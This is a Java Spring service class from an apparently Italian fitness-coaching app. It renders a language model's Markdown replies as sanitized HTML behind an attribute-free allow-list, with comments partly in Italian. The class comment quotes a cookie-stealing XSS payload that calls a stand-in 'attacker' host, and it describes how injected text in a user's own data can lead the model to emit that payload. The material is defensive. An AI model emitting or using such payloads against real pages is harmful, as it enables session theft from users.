package app.myono.service;

import org.commonmark.parser.Parser;
import org.commonmark.renderer.html.HtmlRenderer;
import org.owasp.html.HtmlPolicyBuilder;
import org.owasp.html.PolicyFactory;
import org.springframework.stereotype.Service;

/**
 * Turns the coach's Markdown answer into HTML that is safe to put on the page (spec §7.8).
 *
 * <p>This is the step most often missing from applications built on language models, and the
 * consequence is concrete: a model can be talked into emitting
 * {@code <img src=x onerror="fetch('https://attacker/'+document.cookie)">}, and the text it is
 * repeating may well have arrived inside the athlete's own data. Rendered as raw HTML, that runs
 * with the signed-in user's privileges.
 *
 * <p>Two steps, in this order:
 * <ol>
 *   <li>Markdown is converted to HTML <em>server-side</em>. Doing it in the browser would mean
 *       shipping the model's raw output to the client and trusting a JavaScript library with it.
 *   <li>The result passes an allow-list sanitizer. Anything not explicitly permitted — script
 *       tags, event handlers, styles, iframes — is removed, whatever the model produced.
 * </ol>
 *
 * <p>Links are deliberately <b>not</b> allowed: a coaching answer has no reason to contain one,
 * and a clickable link chosen by a model that can be influenced through the athlete's own notes is
 * a phishing vector. They survive as plain text.
 *
 * <p>The Content-Security-Policy remains the second line of defence, not the first.
 */
@Service
public class CoachReplyRenderer {

    /**
     * What the coach is allowed to emit: enough to write a readable answer, nothing that can act.
     */
    private static final PolicyFactory SAFE_HTML = new HtmlPolicyBuilder()
            .allowElements("p", "br", "em", "strong", "code", "pre", "blockquote",
                    "ul", "ol", "li", "h4", "h5", "h6", "table", "thead", "tbody", "tr", "th", "td")
            // No attributes at all: without them there is no href, no src, no onerror, no style.
            .toFactory();

    private final Parser markdownParser = Parser.builder().build();
    private final HtmlRenderer htmlRenderer = HtmlRenderer.builder().build();

    /**
     * Renders one reply.
     *
     * <p>The method the rest of the application depends on for the promise in this class's name:
     * everything written to a page with {@code th:utext} — the advice under every dashboard box, the
     * chat, the workout tracker's comments — passes through here first, and nothing else may produce
     * a value for those fields.
     *
     * @param markdown the model's raw answer; treated as hostile input regardless of its source
     * @return HTML containing only permitted elements, safe for {@code th:utext}
     */
    public String toSafeHtml(String markdown) {
        if (markdown == null || markdown.isBlank()) {
            return "";
        }
        String html = htmlRenderer.render(markdownParser.parse(withoutStrandedHeadingMarks(markdown)));
        return headingsMarked(SAFE_HTML.sanitize(html));
    }

    /** Un grassetto in testa a un paragrafo o a una voce, seguito da altro testo, e i due punti che può avere dopo. */
    private static final java.util.regex.Pattern LEADING_BOLD = java.util.regex.Pattern.compile(
            "<(p|li)><strong>([^<]+?)</strong>(\\s*:)?(?!\\s*</(?:p|li)>)");

    /**
     * I titoletti del coach (03/11, Luca: «Le parole e frasi importanti è quello che dovrebbero essere un titoletto del testo,
     * in grassetto, e verifica che tutti abbiano i : come il primo sennò non si capisce»): il grassetto in testa a un paragrafo
     * o a una voce, seguito da altro testo, prende la classe {@code coach-head} - il peso dei titoli, mentre il resto del
     * grassetto resta al peso del testo (31/10) - e i due punti, dentro, una volta sola. Dopo il filtro, sull'HTML già sicuro:
     * la classe la scrive il server, e il filtro continua a non lasciare passare nessun attributo del modello.
     */
    static String headingsMarked(String html) {
        return LEADING_BOLD.matcher(html).replaceAll(found -> {
            String text = found.group(2).strip();
            boolean closed = text.endsWith(":") || text.endsWith(".") || text.endsWith("?") || text.endsWith("!");
            return java.util.regex.Matcher.quoteReplacement("<" + found.group(1) + "><strong class=\"coach-head\">" + text
                    + (closed ? "" : ":") + "</strong>");
        });
    }

    /**
     * I cancelletti di un titolo dentro al grassetto, tolti.
     *
     * <p>Il modello scrive a volte un titolo dentro a un elenco numerato e in grassetto - «4. **####
     * Come proteggerti**» - e il markdown lo rende com'e' scritto: dentro al grassetto «####» non e' un
     * titolo, e sullo schermo restano i quattro cancelletti (Luca, 01/10, cerchiato in chat). Si toglie
     * solo il segno in testa a un grassetto, che non e' mai testo voluto; un titolo vero, a inizio riga,
     * resta un titolo.
     */
    static String withoutStrandedHeadingMarks(String markdown) {
        return markdown.replaceAll("(\\*\\*|__)[ \\t]*#{1,6}[ \\t]+", "$1");
    }

    /**
     * The same text with the markup taken back off, for putting one answer inside another prompt
     * and for the one line of it the dashboard prints.
     *
     * <p>Used when a box is told what the other boxes have already advised today, so the five
     * sections read as one plan. The model has no use for the tags and paying for them is paying
     * for nothing; a static method because it is a string transformation and belongs to nothing.
     *
     * <p><b>What comes back is text, not HTML, and it must be rendered with {@code th:text}.</b>
     * The entities are decoded, so the result can contain a literal {@code <} — as a character in a
     * sentence, since every tag was removed first. Both callers today escape it: the dashboard
     * through {@code th:text}, and the prompt builder because a prompt is not a document. Anything
     * putting this through {@code th:utext} would be reintroducing the hole the sanitiser closes.
     */
    public static String toPlainText(String html) {
        if (html == null) {
            return "";
        }
        String stripped = html.replaceAll("<[^>]+>", " ").replaceAll("\\s+", " ").strip();
        return unescape(stripped);
    }

    /**
     * Turns the entities back into the characters they stand for.
     *
     * <p>Stripping the tags is not enough. The sanitiser escapes an apostrophe to {@code &#39;}
     * because it is producing HTML, and what comes out of here is not HTML — it is text, and it is
     * rendered with {@code th:text}, which escapes the ampersand a second time. So the dashboard
     * showed the coach saying "Ecco un&amp;#39;analisi", and the same string went into the next
     * prompt with the same rubbish in it. Measured on the live card, not theorised.
     *
     * <p>{@code &amp;amp;} last, and that ordering is the whole correctness of it: doing it first
     * would turn {@code &amp;amp;lt;} into {@code &lt;} and hand a tag back to a caller who has just
     * been promised there are none.
     */
    private static String unescape(String text) {
        return text
                .replace("&#39;", "'")
                .replace("&apos;", "'")
                .replace("&quot;", "\"")
                .replace("&nbsp;", " ")
                .replace("&lt;", "<")
                .replace("&gt;", ">")
                .replace("&amp;", "&");
    }
}
